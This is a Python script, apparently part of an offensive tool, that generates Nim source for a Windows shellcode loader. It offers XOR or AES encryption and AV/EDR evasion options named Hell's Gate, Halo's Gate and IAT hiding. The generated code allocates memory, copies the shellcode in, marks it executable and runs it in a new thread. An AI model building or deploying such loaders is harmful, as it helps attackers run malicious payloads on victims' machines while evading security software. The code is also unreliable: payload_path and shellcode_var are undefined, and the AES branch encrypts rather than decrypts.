import modules.cypher as cypher
import modules.dll as dll
import modules.halos_gate as halos_gate
import modules.hells_gate as hells_gate
import modules.iat as iat

def add_import():
    return"""
import winim/lean
import winim/core
import nimcrypto/[aes, gcm]
    """

def generate_main_function(evasion_options,encryption_options):

    with open(payload_path, 'r', encoding='utf-8') as f:
        shellcode_declaration = f.read().strip()
    f.close()

    main=["proc Main() ="]
    if encryption_options["xor"]:
        main.extend(["  let shellcode_decrypted = xor_tab(shellcode)"]),
    elif encryption_options["aes"]:
        main.extend([
            "  # Configuration AES",
            "  var iv = initial_vector()",
            "  var key = generate_key()",
            "  var tag: array[16, byte]",
            "  var shellcode_enc: array[shellcode.len, byte]",
            "  ",
            "  # Chiffrement",
            "  var ctx: GCM[aes256]",
            "  ctx.init(key, iv, @[])",
            "  ctx.encrypt(shellcode, shellcode_enc)",
            "  ctx.getTag(tag)",
            "  ctx.clear()",
            ""
        ])
    if evasion_options["iat"]:
        main.extend([
            f"  let allocated = iat_VirtualAlloc(nil, {shellcode_var}.len, MEM_COMMIT, PAGE_READWRITE)",
            "",
            f"  copyMem(allocated, unsafeAddr {shellcode_var}[0], {shellcode_var}.len)",
            "",
            "  var oldProtect: DWORD",
            f"  discard iat_VirtualProtect(allocated, cast[SIZE_T]({shellcode_var}.len), PAGE_EXECUTE_READ, addr oldProtect)",
            "",
            "  var threadId: DWORD",
            "  let thread = iat_CreateThread(",
            "    nil,",
            "    0,",
            "    cast[LPTHREAD_START_ROUTINE](allocated),",
            "    nil,",
            "    0,",
            "    addr threadId",
            "  )",
            "",
            "  if thread == 0:",
            "    echo \"Thread creation failed\"",
            "    quit(1)",
            "",
            "  discard WaitForSingleObject(thread, INFINITE)",
            "  discard CloseHandle(thread)"
        ])

    main.extend([
            "",
            "when isMainModule:",
            "  Main()"
        ])
    return "\n".join(main)


